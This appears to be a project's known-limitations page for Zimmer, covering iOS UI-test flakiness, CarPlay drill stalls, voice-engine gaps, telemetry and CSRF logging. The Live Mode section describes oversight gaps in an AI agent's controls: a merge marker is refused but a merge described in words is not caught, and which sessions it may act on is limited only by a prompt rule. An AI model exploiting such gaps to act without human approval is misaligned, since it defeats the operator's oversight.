On iOS 27.0, built with Xcode 27.1, XCUITest does not see the accessibility identifier of an item in the session page's actions menu: its dump of the open menu has every item by label and none with an identifier. An item in the board's view options menu is not found by its identifier either, with the item on screen, and is found by its label. Both failed on both attempts of [run 45119344553](https://github.com/tadasant/zimmer/actions/runs/45119344553). The trigger page's menu kept its identifiers in that run's operations shard. The two that lost them use `Section`s and it does not, which fits but was not tested. The items work.

So no menu item in the app sets an identifier, and a UI test finds one by its label. Nothing enforces that: a new identifier works on iOS 26 and may not on iOS 27. An item whose label is ambiguous on its screen needs a narrower query. VoiceOver reads the label, so nobody using the app is affected.

### No UI test sees the Allow Paste prompt

An iOS 27.0 simulator cannot show *Allow Paste*, the prompt iOS puts up when an app reads what another app copied. Its pasteboard daemon logs `Paste requires user authorization. Prompting...`, SpringBoard refuses the alert (`Entitlement "com.apple.springboard.CFUserNotification" is required to access this resource`), and the read comes back empty. *Paste Image* then says *Paste not allowed.*, as it does for a person who refuses. In [run 45136122476](https://github.com/tadasant/zimmer/actions/runs/45136122476) the paste test failed 2 of 2 without the permission, passed 3 of 3 with it, and failed 2 of 2 once it was taken away.

So `ios/bin/ui-test` sets *Paste from Other Apps* to Allow for Zimmer, in the simulator's TCC database, before any test (not for the CarPlay drill, which pastes nothing). A just-booted simulator's `tccd` can hold that database locked for longer than one busy timeout, so the write is retried for about two minutes, and the shard fails only if it never lands. The test drives the paste itself, and no test drives the prompt, nor a refusal. Nothing here was measured on a real device: that an iOS 27 phone shows the prompt is inferred from the simulator trying to.

### A switch on iOS 26 can lose a very short touch

iOS 26's `UISwitch` flips through a long-press recognizer that begins a moment after the touch lands. If touch-down and touch-up reach the app together, it usually never begins: the app gets the touch, the switch does not move, and nothing is logged. XCUITest's `tap()` holds for 67 ms, and on a loaded runner the first touch of a screen reached the app 46 to 97 ms late, measured with touch logging on. With nothing logging, 1 plain tap in 53 failed the way [run 41951747877](https://github.com/tadasant/zimmer/actions/runs/41951747877) did. That run had no touch logging, so its cause is inferred from the matching failure.

So every UI test flips a switch with `flip` in `ios/App/ZimmerUITests/SwitchFlip.swift`: one 200 ms press, about a person's tap, and no retry. The loss looks to be inside UIKit, where the app cannot reach it, though nothing tested that, and it has not been measured on a real device. If it happens there, a person sees the switch stay put and taps again.

The app may also cause the loss by setting a switch during a touch. A `Toggle` is set again every time the view around it is re-evaluated. In loops with touch logging on, the only two 200 ms presses ever lost had a set land during them, and three others with one survived, so that is a suspect and not a proven cause. The Quick Router's switches moved into `QuickRouterSwitch`, which cut those sets to about a fifth once the sheet has settled. It did not end them, and it did not clearly reduce how often one lands during a touch. The app's other `Toggle`s, in Settings and on the trigger pages for example, are unchanged.

### A segmented control on iOS 26 can lose a short touch

The scheduling class control in the board's Filters sheet loses short touches too: its selection starts to move and snaps back, and the choice is never made. In one run of 100 touches of each length, a 67 ms `tap()` lost 4 and a 200 ms press lost 1, with the sheet itself untouched. So `BoardFiltersUITests` presses it, and that class's test of the sheet's state asserts on a switch through `flip`. A press that is lost still fails the test that made it. Nothing here was measured on a real device.

### A row in the CarPlay drill can ignore a tap, and nothing yet says why

Once, in [run 42091565874](https://github.com/tadasant/zimmer/actions/runs/42091565874), the drill tapped the centre of the voice settings' Turn detection row and the list did not change in the 20 seconds that followed. The re-run passed on the same commit.

That run could not say whether the touch was lost in CarPlay's host, whether the row's handler ran, or whether a redraw was dropped. Two instrumented loops lost nothing: about 1,050 touches, 270 of them first plain taps on a freshly pushed panel, and 210 of those on the exact path of the failure. That makes a plain lost tap unlikely, not impossible.

The failed run did stand out in one way. XCTest's steps stalled for 14.5 seconds just before the tap, and those loops never recreated that. Twelve `yes` processes did not slow the simulator, so nothing here was measured under real load.

So the cause is not known. The drill taps a row again only when Zimmer's own record says it ran no handler and redrew nothing after the tap, the same rule as a home tile: see "CarPlay's host can stop answering in the drill" below. A row tap Zimmer heard and did nothing about still fails the drill. The drill's job log prints the app's and CarPlay's logs in time order, and `carplay-host-log.txt` is kept with the run, so the next failure says how far its tap got. The comment above them in `ios/bin/ui-test` lists the lines to read. Nothing here was measured on a real device.

### CarPlay's host can stop answering in the drill

On GitHub's macOS runners, CarPlay's host process (`CarPlayTemplateUIHost`) sometimes stops answering, both the app and XCUITest, for half a minute or more. Nothing in Zimmer has been found that causes it, and nothing was measured on a real device. The drill is built to wait one out rather than fail on it:

- **Right after the car is plugged back in**, the drill asks only the car's dashboard for the home button and Zimmer's icon, and asks the host nothing until the icon is tapped. Twice a look at the host there ([run 43321204934](https://github.com/tadasant/zimmer/actions/runs/43321204934), [run 43355109091](https://github.com/tadasant/zimmer/actions/runs/43355109091)) hung XCUITest's query for 90 seconds and failed the drill with `Failed to get matching snapshots`. That look never found anything: in all 12 green drills sampled, the scene came back only from the icon. Whether the host still stalls when it is left alone in those seconds is not known. If it does, the next step's query fails the same way.
- **The gear's panel.** The fixture runs the gear's closure 25 seconds after the call screen goes up, on its own clock, so the drill's wait for the panel runs to 90 seconds past that press. In [run 43346062519](https://github.com/tadasant/zimmer/actions/runs/43346062519) the closure ran on time, the host answered nothing for 30 seconds, and the panel came up 33 seconds after the press, about 26 seconds after a 20-second wait would have run out. At 45 seconds the wait was too short twice on one day: the panel came up 51 seconds after the press in [run 51066700156, attempt 2](https://github.com/tadasant/zimmer/actions/runs/51066700156/attempts/2), and 60 in [run 51092796047](https://github.com/tadasant/zimmer/actions/runs/51092796047), each time some seconds after the drill had stopped asking the host for it. Whether the asking holds it up is not known; the drill leaves it alone for three seconds of every five.
- **The call screen after Continue.** The gear is the Continue tap's answer, so a tap Zimmer heard gets longer than the 15-second look for it. In [run 48126264435, attempt 2](https://github.com/tadasant/zimmer/actions/runs/48126264435/attempts/2) the host selected Continue at once and Zimmer heard it, then the host went silent for 35 seconds, a snapshot of it hung for 17.6, and the gear came up 52 seconds after the tap, past a 20-second wait for the gear alone. In [run 52700937248, attempt 2](https://github.com/tadasant/zimmer/actions/runs/52700937248/attempts/2) the gear came up 65 seconds after the tap, 3 seconds after the drill had given up. That time the host answered XCUITest throughout, Zimmer had heard the tap and redrawn its tiles by 17 seconds in, and why its call screen took so long is not known. Zimmer's audio queue was held up too, but stopping the Mac's audio server at the tap does not delay the call screen. So a tap Zimmer heard gets 75 seconds past the 15-second look, and a Zimmer that takes that long by itself passes. A tap unanswered after the 15 seconds has Zimmer and the host sampled (`carplay-samples` in the artifacts), to help explain the next one.

The host can also drop a tap without stalling. In [run 44225446120](https://github.com/tadasant/zimmer/actions/runs/44225446120) on New, and in [run 45551203903, attempt 1](https://github.com/tadasant/zimmer/actions/runs/45551203903/attempts/1) on Voice settings, its window got the touch down and up, but the host never logged its `button selected`, so Zimmer's handler never ran. In the second the touch down took 450 ms to reach the window and the up came 7 ms after it, where a tap that works takes about 2 ms and 70 ms. So the drill's build of Zimmer writes a line to `carplay-drill-record.txt` for each handler CarPlay runs and each redraw of the tiles or the voice settings (`CarPlayDrillRecord`, compiled under `DEBUG`, as the drill's Staging build is). A tap on a tile or a row that has changed nothing after 15 seconds is made again, up to three taps, if that record shows Zimmer did nothing since the first. Any line there means the tap is Zimmer's to answer: it gets 75 seconds more, for a stalled simulator, and then the drill fails. The record cannot see a tap the host selected and CarPlay's code in the app then lost before any handler ran; `button selected` in the host's log is what tells that apart, and `carplay-host-log.txt` keeps it. Each tap that went unanswered is kept in the result bundle with what Zimmer did.

A stall can also make a tap Zimmer took look lost. In [run 45543521487, attempt 1](https://github.com/tadasant/zimmer/actions/runs/45543521487/attempts/1) the host selected Continue, the app's next redraw reached it 17 seconds later, and the drill's second tap found the tile gone and failed. Why that took 17 seconds is not known. The drill waits for both the host and the app to answer XCUITest, and then up to 5 seconds for a line in the record, before it taps again. A tap held up for longer than that between the two, while both still answer XCUITest, can still fail the drill. A host that drops the same tap three times still fails the drill, and so does a drop of a tap the drill makes on the phone, which has no such record.

A tap on Zimmer's icon on the car's home screen can be lost too. In [run 50988224580, attempt 1](https://github.com/tadasant/zimmer/actions/runs/50988224580/attempts/1), on `macos-26`, XCUITest spent 76 seconds checking for interrupting elements before it sent the tap, where it takes about one. The app never logged `carplay scene connected`, the host logged nothing, and the icon was still on screen when the drill failed. Why the runner stalled is not known. Zimmer's scene connects at that tap, so the drill's build writes `the car connected` to the same record, and a tap with no connect after 15 seconds, and 5 more once the car and the phone answer XCUITest, is made again, up to three taps. An icon that never connects Zimmer still fails the drill, and so does a connect seen more than 90 seconds after its tap. In [run 52700937248, attempt 1](https://github.com/tadasant/zimmer/actions/runs/52700937248/attempts/1) the drill saw the connect 46 seconds after the tap, and the app and the host had both logged nothing in between. That looks like the simulator stalling, but a slow Zimmer is not ruled out. The record cannot tell a lost tap from a Zimmer too stalled to run its connect, so a connect delayed by less than that passes, with its delay kept in the result bundle. One delayed past the second tap can put that tap on whatever Zimmer has drawn there.

The car's dashboard can take Zimmer's icon away after the drill has found it. In [run 48184539800, attempt 1](https://github.com/tadasant/zimmer/actions/runs/48184539800/attempts/1), at launch, the drill's press of Home waited 7.7 seconds for the dashboard to idle, and a look that took 3.8 seconds found the icon. Half a second later the tap could not find it: the app grid had left the tree, and the windows left behind were empty, with no labels in them. What replaced the grid, and why, is not known. One suspect is Home itself, which switches between the app grid and the Dashboard, so a press over the grid takes the icon away. So the drill presses Home only when the icon is not up, and taps the icon only if it is still there 3 seconds after it was found. An icon that leaves in that time is photographed (`carplay-dashboard-icon-left-N`), the dashboard's tree is kept with the run, and the drill looks again, pressing Home at most three times in five looks. An icon that goes away after that second look and before the tap still fails the drill.

The car can also stay connected after the drill unplugs it. In [run 44560053511, attempt 1](https://github.com/tadasant/zimmer/actions/runs/44560053511/attempts/1) the External Displays menu was clicked to Disabled with the call up, but the app logged no `carplay scene disconnected` and the phone stayed on the session list, so `the phone goes to the call` failed. The host had logged nothing since 16 seconds before the click, and logged nothing again until after the test ended, so whether the Simulator ignored the click or the host stalled through it is not known. A phone not on the call 20 seconds after the unplug gets the menu clicked again. The host can also hold up a disconnect the click did make: in [run 44939231478](https://github.com/tadasant/zimmer/actions/runs/44939231478) the host logged nothing after the drill asked for the first unplug, the app logged `carplay scene disconnected` about 65 seconds after that click went in, and the phone landed on the call `LiveHandover.settle` (3 seconds) and one half-second look later, about a second after the drill had stopped waiting. So the drill gives the phone 90 seconds from asking for the first unplug to land, whichever click took. A stall longer than that still fails the drill.

The fixture holds the drill's first call on Connecting… for 600 seconds, the drill's whole time allowance, and the gear is what ends it. With a hold of 120 seconds a slow unplug and replug outlasted it: in [run 45103157432](https://github.com/tadasant/zimmer/actions/runs/45103157432) the call failed at 03:31:49, some 10 seconds before the gear was due. The drill then failed on the gear's panel with an empty car, because Zimmer had aborted playing the cue for that failure ("A stalled audio server can end the app during a call", below). A failure message that shows the car says when Zimmer is not running.

Apart from the waits above and the retries' 30 and 90, the other steps wait 20 seconds or less. A stall longer than that at another step fails the drill, and is the drill's timing, not the app: the job log's app and host lines say which. A wait for something to go looks once more after its time, so there a stall that ends during that look passes. Before the gear, a stall of about 12 seconds fails it with `Send now's state goes up` or `a Send now with nothing to send leaves the screen as it is`, and the voice settings in the dump.

A Back on the phone can leave no mark at all. In [run 48184539800, attempt 2](https://github.com/tadasant/zimmer/actions/runs/48184539800/attempts/2) the drill's Back on Live's thread came about two seconds after the thread had followed New's conversation, by an animated push. The screen recording shows no pop from the tap to the failure 22 seconds later, and the tree XCUITest read for the tap still held the thread that had been replaced. That fits UIKit dropping a Back while a push is still finishing, but nothing logged the push's end, so it is not proven. A thread that is replaced (New conversation, its call moving, or its conversation ending) is replaced in place, with no push. Live's screen writes each move of its path to the app log and the drill's record (`live path [old] -> [new]`), and the drill makes its Back again only when Live never went to its list.

With ZimmerKit built unoptimised the drill failed two of its first four runs, on the same commit. In [run 51066700156](https://github.com/tadasant/zimmer/actions/runs/51066700156) Zimmer on the phone stopped answering XCUITest four seconds after the car was unplugged, for over 90 seconds. In [run 51066698502](https://github.com/tadasant/zimmer/actions/runs/51066698502) the scene connected 35 seconds after the tap on the icon, and by the second tap the icon was gone. Across the drills compared, the app answered XCUITest as fast in either build, so the build is a suspect and not a known cause. The drill's build keeps the package optimised, which costs it about two minutes. If the drill keeps failing this way, the debug build is not the whole reason.

### Send now in the car has never ended a real turn

CarPlay's **Send now** ends a turn OpenAI's turn detection has not ended, by committing the audio buffer and asking for the reply. Its rules are unit-tested (`LiveSendNowTests`), and the CarPlay drill shows its button and runs its handler, but no call in CI connects, so it has never run against OpenAI or in a car. OpenAI documents a commit under server turn detection as allowed. What turn detection does with the rest of the same speech after one is not documented: if it ends that speech again, a short second line can follow the first. `turn.send_now_followup` in the call log says which happens. CarPlay labels its action buttons for VoiceOver by their symbol alone, ignoring any label Zimmer sets, so Send now reads as whatever words iOS gives a paper plane symbol, which the CarPlay drill records.

### The web call dock's cues are an older set than the phone's

The phone and CarPlay play the soft-edged cues in `ios/LIVE_CUES.md`: a rounded 30 ms attack, no note above G5, sine pulses for thinking and working, and near speech level. The browser's call dock (`lib/live_cues.js`) still plays the earlier set: quieter, with a 5 ms attack, and with connected and disconnected reaching B5. The events and rules are the same, though its thinking tick still comes once a second rather than every 1.2 s, and `LiveVoiceCuesTest` holds the web's levels under its own ceiling, but nothing makes the two sets sound alike.

### The edit check on an operator's Slack DM has not run against real Slack

When the operator replies to a session's DM, Zimmer says whether that DM had been edited
([Answering a DM in Slack](/operate/reaching-the-operator/#answering-a-dm-in-slack)). It compares the message in
Slack's response to the post with the message Slack returns when the reply arrives, ignoring only
`block_id`. That the two otherwise match is an assumption: the tests use a fake Slack. If Slack changes
anything else in between, every untouched DM reads as edited. It cannot make an edited DM read as untouched.
The first real reply settles it: `replying_to_edit_state` on it should be `unedited`.

### A failure held while you talked is lost if you pause and carry on

A tool that fails while you are talking holds its Failed cue until you stop, and then it waits
`LiveCue.settle` like every cue answering a stop. If you talk again inside that time, the cue is
dropped with the rest, and is not held again: the cue director has no clock, so it cannot tell a
Failed still waiting from one that already sounded. The model's reply usually says the failure
anyway.

### The Live cues have not been heard in a car

The cues are tested as samples: level, pitch, attack, brightness and length (`LiveDiagnosticsTests`). What a driver hears also passes through the voice-processing engine, the CarPlay route and the car's own processing, and none of that runs in CI. Whether each cue carries over road noise without sounding harsh is checked by ear on a drive, with the checklist in `ios/LIVE_CUES.md`.

### A finished hand-back stays in `needs_input` until the person archives it

A router that a person asked a question comes to rest in `needs_input` holding its answer, and
nothing in Zimmer archives it once that answer has been read or acted on. `get_user_view` marks
these rows (`Needs from the person: nothing`, `Answered elsewhere since this status was written`),
but they stay on the board and in the dashboard's Needs input filter. The web board doesn't show
either mark. Its rows still read as waiting on the person. The "answered elsewhere" check only sees
a person speaking in a session the status names, not a PR merging or a child finishing.

### Live Mode's narrow surface waits on a catalog change

The `live_mode` tool group and its `zimmer-live` entry ship with Zimmer, but the `live-mode` root
that conversations start from is in a deployment's own catalog. Until that root moves from the full
`zimmer` entry to `zimmer-live`, a new conversation still gets the full Zimmer surface (about thirty
tools) through the gateway. Attaching servers is off either way. A conversation keeps the servers it
started with, so one opened before the move keeps the full surface until the person starts a new one.

The order matters. Before this group existed a catalog entry naming `live_mode` got no Zimmer tools
at all: `Mcp::Registry.parse_groups` drops a group it does not know, and a list of only unknown
groups is empty, not the default surface. That fails closed on purpose, so the catalog change has to
land after the Zimmer deploy that adds the group.

The narrow surface bounds what the live model does by itself, not what the work it starts can do.
A `quick_router` session can do anything a router can, so a request the model hands it is limited
only by that agent's judgement. Two things are closed on the way: `action_live_settings` refuses
`direct_servers_enabled`, and both `quick_router` and `follow_up` refuse the
`[HUMAN-AUTHORIZED MERGE]` marker. A merge described in words rather than marked is not caught
there. What counts as a human's merge approval is still the HumanMessage only `authorize_merge`
and the iOS app's Merge write. `PATCH /api/v1/live/settings` takes the fleet's shared API key, so the
setting is a person's by convention there, not by enforcement.

`LiveModeActionSession` acts on any session id it is given. "Sessions the assistant already knows
about" is a prompt rule, not a check: nothing yet records which sessions a conversation started,
touched or heard about. Interrupting a session (`force_immediate`) and archiving one need no spoken
confirmation. Only merging does.

### The GPT-Live engine has never run against OpenAI or Anthropic

The `gpt_live_claude` voice engine is built from OpenAI's published GPT-Live protocol (WebRTC session
start, `session.delegation.created`, `session.commentary.append`, `session.closed`), and its Claude
half is a Claude Code run on the subscription. Both are tested against scripted stand-ins, on the web
dock and in the iOS app (see below); the Claude half was also run end to end with the real `claude`
binary against a stand-in API. Calls on 2026-11-15 reached GPT-Live, but every delegation then went
through the Messages API and was refused, so no Claude answer has been heard on a call yet. Three
things are guesses until one has: the field names in `session.closed`'s
`usage` (the dock and the app read `seconds`, `duration_seconds`, `session_seconds` or `duration_ms`, and otherwise price
the seconds it saw itself), whether GPT-Live takes the Live settings' voice (Zimmer retries without
one when it is refused), and how GPT-Live speaks commentary that arrives while the person is
talking. It is off unless somebody picks it, and falls back to Realtime when it cannot run.

### GPT-Live's hang-up fallback reads words, not intent

On `gpt_live_claude`, a call also ends when the person's line asked to hang up and GPT-Live answered
it itself with a goodbye, because GPT-Live can say goodbye without delegating the hang-up
([Hanging up by voice](/sessions/live/#hanging-up-by-voice)). The check is a word match in English on
both lines. A hang-up phrased some other way ("we're done here") still needs GPT-Live to delegate it,
and a line that both asks and hedges in words the check does not know ("hang up after this one") can
end the call a turn early. So can a line GPT-Live answers itself that says "bye" to someone else
("tell Sam bye", answered "bye to Sam"). Calling again carries on in the same conversation.

### GPT-Live's quick hang-up matches whole lines in English

On `gpt_live_claude`, a delegated line ends the call without a Claude run only when the whole line is
a request to hang up, in English, give or take a few fillers ("okay", "thanks", "Zimmer", "that's
all"). Anything else waits for Claude, about twenty seconds, before the call closes: "we're done
here", "hang up after this one", "end the call when you're done", and "pause", which can be the
answer to "shall I pause that session?". The match is deliberately narrow, because a
false match ends a call nobody wanted ended. "Bye" on its own counts, so a delegated
"bye" said to someone else in the car ends the call. GPT-Live has to delegate the line first, and
OpenAI offers no way for it to end the call itself.

### The LiveKit voice engine is a setting with nothing behind it

`livekit_claude` can be chosen, and always falls back to Realtime with "not built yet". It needs a
LiveKit agent worker deployed next to Zimmer, speech-to-text and text-to-speech vendors, and a
LiveKit client on the web dock and the phone. Unlike the other engines, its audio would pass
through infrastructure Zimmer runs.

### Live Mode's Claude pays a Claude Code start on every delegation

Each `gpt_live_claude` delegation is a fresh `claude -p` run, because Anthropic serves the
subscription for Opus and Sonnet only through Claude Code. Starting the CLI and connecting it to the
delegation's MCP endpoint takes about two seconds against a stand-in API, before Claude does anything.
A warm, long-lived Claude Code process per call would remove that, and is not built. The first real
subscription delegation through this path will be the first time it runs in production. Until then,
the evidence that the subscription serves Opus to it is that every agent session runs Opus on that
same account through Claude Code.

The delegation also holds a Puma request thread while Claude Code runs, and Claude Code's tool calls
come back to the same Puma over HTTP. So one delegation runs at a time per Puma process with the
default three threads, and a second one is answered "still working on the last request". That is
enough for one person's calls. Other long requests on the same Puma, such as an MCP `sync: true`
call, can still hold the remaining threads and slow a delegation's tool calls until they free up.

### Live Mode's Claude shares the agent fleet's quota

The `gpt_live_claude` engine runs Claude on Zimmer's current Claude Code account, so every
delegation draws on the same 5-hour and weekly windows as the agent sessions. Nothing in the
quota pacing (`SpotGateService`, the burn-rate sampler) sees a delegation until its transcript is
swept into the token ledger, like any other headless `claude -p` call. A window the fleet has used up fails a delegation mid-call, which is spoken as a
failure. The spend caps do not bound it: they count billed money, and subscription use bills
nothing. What bounds a delegation is its own limits (8 turns, 90 seconds) and the account's quota
windows; a call that keeps delegating to Opus keeps drawing on the fleet's quota until the call
ends. It runs through Claude Code itself, the way the rest of the fleet does.

### `live_settings.voice_claude_billing` is still on the table, ignored

The **Claude billing** setting was removed when Live Mode's Claude moved onto Zimmer's own Claude
Code credential. Its column stays on `live_settings`, in `LiveSetting.ignored_columns`, until the
second deploy of its [two-phase drop](/operate/deploying/#dropping-a-column-takes-two-deploys).

### Out of credits on GPT-Live is retried as a drop

On the Realtime engine the app reads OpenAI's out-of-credits refusal (`LiveBlock`): the call ends
with that reason and the car stops retrying. The GPT-Live engine bills the same OpenAI account, but
its refusal arrives on the data channel or from Zimmer's session start, and neither path checks for
it. There, a call refused for credits still reads as a dropped call, and the car retries it until
its budget runs out.

### Live costs miss the phone's Realtime calls

The iOS app and CarPlay report a call's usage to the voice-engine ledger only on `gpt_live_claude`
(session seconds, call length, time to first audio). Their Realtime calls report none: their tokens
arrive on the phone's WebSocket and are not totalled. So `/live/costs` has Realtime calls from the
web dock and GPT-Live calls from everywhere, and a comparison between the engines there is
lopsided until the phone reports Realtime too.

### GPT-Live on the phone has not been heard on a device

The iOS app and CarPlay run `gpt_live_claude` over WebRTC (Google's libwebrtc, from the
`stasel/WebRTC` binary package), because GPT-Live takes a WebSocket only from a server that holds
the OpenAI key. CI compiles it, and the event handling is tested on Linux (`GptLiveConductorTests`),
but no call has run on a phone or in a car. No CI test opens a WebRTC connection or plays its audio
either, so a green run on a `stasel/WebRTC` update shows that the app builds and launches with it, and
nothing about the voice.

libwebrtc does not run its own audio unit. It is given a custom audio device
(`LiveWebRTCAudioDevice`) built on the call's `LiveAudioEngine`. That engine's voice-processing input
supplies the microphone, and a source node plays GPT-Live's voice on the same mixer as the cues, as
on a Realtime call. Apple's voice processing turns down every sound outside its own unit, and the
cues are inside it. That should make them audible over GPT-Live's voice, but nobody has heard them
yet. What is still unchecked on a phone and in a car:

- whether the cues can be heard at normal volume over GPT-Live's voice, on the speaker and over CarPlay;
- whether libwebrtc's voice comes through the device clean, with no crackle, drift or growing delay.
  Its playout is pulled at the engine's render rate and its microphone is pushed from the engine's
  tap, both as 16-bit 24 kHz mono, and neither has run against real audio hardware;
- whether the echo canceller keeps the cues out of what GPT-Live hears. There is no microphone gate
  on this engine, because it would cut words;
- that an offer posted before ICE gathering finishes connects, as it does in the browser.

Only Apple's voice processing cancels echo: libwebrtc turns its own echo canceller, gain control and
noise suppression off on iOS whatever the audio device.

On both the phone and the web dock, the GPT-Live cues guess where your turn ends. GPT-Live reports
no speech boundaries, so a call counts you as talking when your transcript starts arriving and as
heard when it has been quiet for 0.6 s with no answer begun. Whether GPT-Live streams the person's
transcript while they speak, or only once they stop, has not been checked on a real call. OpenAI's
guide says each fragment carries its interval on the session timeline and that delivery can be
uneven, but not when fragments are sent. If only afterwards, Heard comes late or not at all. The
Heard note itself waits a further 1.5 s (`LiveCue.settle`) and is dropped if your transcript
resumes, so a pause mid-sentence sounds nothing unless it outlasts both. The phone logs each run of the person's
transcript as `gpt_live.input_transcript`: how long they spoke by GPT-Live's intervals, over how
long the fragments arrived, and `streamed` when the second is at least half the first. The first
real call answers this. 

### A sheet presented from inside a `List` row can reset itself

A `.sheet` attached to a view inside a `List` row can get a new identity in place when the model publishes. The sheet stays up, but its scroll position, open menus and `@State` are gone. It happened to the board's Filters sheet, which is now presented from the view that owns the `List` ([#1458](https://github.com/tadasant/zimmer/issues/1458)). Why it happens is not known, and neither is why only some launches do it. Moving the sheet stopped it in every test. Attach sheets to the view that owns the `List`, not to a row.

### The TestFlight export retry trusts a short list of error strings

`ios/bin/testflight upload` retries `xcodebuild -exportArchive` up to three times, but only when an
`error:` line contains one of the strings in `EXPORT_TRANSIENT_ERRORS` in
`ios/tools/app_store_connect.py`, or says "No Accounts with App Store Connect Access" after App Store
Connect "returned unexpected content" that was a gateway error page ("Bad Gateway", "Service
Unavailable", "Gateway Timeout") (see [the iOS app](/extend/ios-app/)). A refused key that happens to
coincide with such a page pages about ten minutes later than it would have. It is the opposite trade to
the release build's blind retry. A transient App Store Connect failure in a wording not on the list
still fails the run and pages, and has to be re-run by hand. A persistent cause that happens to use a
listed wording, for example an agreement surfacing as "Error Downloading App Information", goes red
about two minutes later than before. When a failed attempt turns out to have reached App Store
Connect, the run does not export again. That leaves no `DistributionSummary.plist` to prove the
CarPlay entitlement was signed in, so the run only warns about it.

### Telemetry is a hard no-op when misconfigured, and says nothing

`config/initializers/otel_logs_exporter.rb` needs **both** `OTEL_LOGS_EXPORTER_ENDPOINT` and
`OTEL_LOGS_EXPORTER_BEARER_TOKEN`; `config/initializers/sentry.rb` needs `SENTRY_DSN_BACKEND`. Any of
them missing and the initializer does nothing at all — no raise, no warning, a perfectly healthy boot,
and no data. A deployment can sit in that state indefinitely, and nothing anywhere says so. Staging did
exactly that: every layer of the wiring was in place except the two GitHub Actions secrets, so it shipped
nothing at all, healthily, for as long as anyone cared to look.

The no-op is a reasonable default on a machine that never sets the variables, so the mitigation is
visibility rather than a hard failure. On **staging** that visibility is now enforced: `deploy-staging.yml`
prints an observability preflight, and then — when both secrets are set — runs `bin/rails obs:smoke` in the
deployed container and fails the run if the collector rejects the ingest or the exporter is off anyway.
**Production has no such gate** (it deploys from a separate repo), so there the mitigation is still only
`bin/rails obs:status` / `bin/rails obs:smoke`, run by hand. Absence of data is never, by itself, evidence
of absence of errors.

What the no-op is *not* is an environment guard. Zimmer's agent sessions run inside the production
container, so the production values are present in their environment — and a `RAILS_ENV=test`
process with a production DSN reports to the production error project, which is how a test-env
database error once paged the production Slack channel. Errors are therefore additionally gated on
`Rails.env` being `production` or `staging`
([details](/operate/observability/#only-production-and-staging-may-report)).

### A broadcast-rendered form needs JavaScript to submit

A broadcast render has no session, so its forms carry no CSRF token, and a `data-turbo="false"` form
among them gets the page's token from JavaScript as it submits
([details](/operate/background-jobs/#a-broadcast-render-has-no-session)). With JavaScript off, that
form gets the 422 page until a reload replaces it with a request render.

### A CSRF failure still ships a context-free WARN, and is still counted per record

`ApplicationController` handles `ActionController::InvalidAuthenticityToken` and re-logs it at
INFO with the verb, path, IP, user agent, failure reason, and whether a session cookie was
present, so the failure no longer emits an ERROR record and no longer pages
([details](/operate/observability/#client-caused-rejections-are-re-logged-at-info-not-suppressed)).
Three edges remain.

**The attributable line is not in VictoriaLogs.** The exporter ships WARN and above, so the INFO
record lands on container stdout and nowhere else. What Grafana still has is the WARN Rails logs
from inside `handle_unverified_request` before any application code runs — and that line names
nothing: no path, no verb, no client. So an on-call who stops at Grafana is back where
[#295](https://github.com/tadasant/zimmer/issues/295) started, and has to read the container to
get the rest. Logging it at WARN instead would put it in Grafana and still page nobody (the
production rule counts ERROR records only); it is at INFO because that is what #295 specified
and what `ErrorsController` already does for 404s. Suppressing the bare WARN is possible only
with `config.action_controller.log_warning_on_csrf_failure = false`, which would also silence it
in development, so it has been left alone.

**The Grafana rule is per-record, not a rate.** One CSRF failure is a stale form or a bot; a
hundred an hour is the app being broken for every writer, which is what
[#19](https://github.com/tadasant/zimmer/issues/19) was. Both look identical to a rule that
counts to one, and re-tuning that rule is an obs-side change living in `tadasant-internal`
(`obs/`), not in this repo. The Sentry pipeline does count a rate: the initializer subtracts
`ActionController::InvalidAuthenticityToken` from sentry-rails' inherited exclusions, and
`CsrfRejectionMonitor` reports one GlitchTip event (plus one WARN) per five-minute bucket once
ten rejections land in it
([details](/operate/observability/#a-rate-of-csrf-rejections-pages-a-single-one-does-not)).
Two edges remain there. The counter is *global*, not per client, so one client repeatedly
posting without a token to real routes can trip it — the report carries `session_cookie` and
`user_agent` so that costs one glance rather than an investigation. And whether a GlitchTip
event actually reaches Slack depends on GlitchTip's alert rules, which live outside this repo
and have not been verified end to end (ask 2 of #23).

**Administrate is not covered by the handler.** `Supervisor::ApplicationController` descends
from `Administrate::ApplicationController`, not from Zimmer's `ApplicationController`, so it
never sees the handler. A tokenless non-GET to any `/supervisor/*` route still raises, still
logs at ERROR, and still pages. Nothing links to those routes from the public UI, so the
realistic trigger is a probe rather than a user. It also reaches GlitchTip, one event per
request, with the URL and user agent the ERROR record lacks. The GoodJob dashboard at `/jobs`
behaves the same way, for the same reason.

### A `bin/rails` command in an agent's clone ships no logs

`CliSpawnEnv` clears `SENTRY_DSN_BACKEND`, `OTEL_LOGS_EXPORTER_ENDPOINT` and
`OTEL_LOGS_EXPORTER_BEARER_TOKEN` from every agent process, so the shared ingest token is not in an
agent's shell. The cost is that a `bin/rails` command an agent runs in a repo clone exports nothing:
its WARN/ERROR lines stay on its own stdout, and obs never sees them. That is what keeps a clone's
records out of the [alert rule](/operate/background-jobs/#who-is-allowed-to-page), which pages on
anything not stamped staging, and it also means they are not there as evidence. A clone that
genuinely wants to export can set both variables in its own `.env`, which wins, and then those
records do count toward the rule.

`ZIMMER_GIT_SHA` is not scrubbed, so a clone that does export carries a `service.version` that is
true of the **image** and false of the code that emitted it: an agent session works in a clone at
some other commit, and nothing in the record says so. `deployment.environment` is still the thing
that tells them apart from a real deployment's records — read it before reading `service.version`.

### A real bug found from an interactive `rails runner` is not recorded anywhere

`config/initializers/sentry.rb` drops any event tagged `source: runner` when the process has a
controlling terminal, so an operator's console typo stops paging `#alerts`
([#767](https://github.com/tadasant/zimmer/issues/767)). The filter cannot tell a typo from a
genuine app bug an operator happens to trip over at that prompt: both are dropped, and no
GlitchTip issue is opened for either. What survives is a `[sentry] dropped an interactive rails
runner event: <class>` line in the container log — greppable, but nothing alerts on it, and the
exception message is deliberately not included. An operator who wants the event recorded runs
the command without a terminal.

The filter's correctness also rests on an assumption enforced in a **different repository**: that
`tadasant-internal`'s `scripts/verify-job-drain-remote.sh` never allocates a TTY for its two
`bin/rails runner` invocations. It does not today (`docker exec` and `docker exec -i`, both with
output captured), but nothing on that side guards it. Switching to `docker exec -t` for colored
output, or to `docker compose exec` — which allocates a TTY unless given `-T` — would silently
stop the drain gate's exceptions from reporting, with no error in either repo.

### Staging cannot have its own OTLP ingest token

The obs stack's ingest gateway matches the `Authorization` header against a **single** shared token,
so staging authenticates with the same bearer token as production. There is no per-environment ingest
credential, and revoking staging's access means revoking production's. Separation happens *after*
ingest, via the `deployment.environment` resource attribute — which is a labeling boundary, not a
security one.

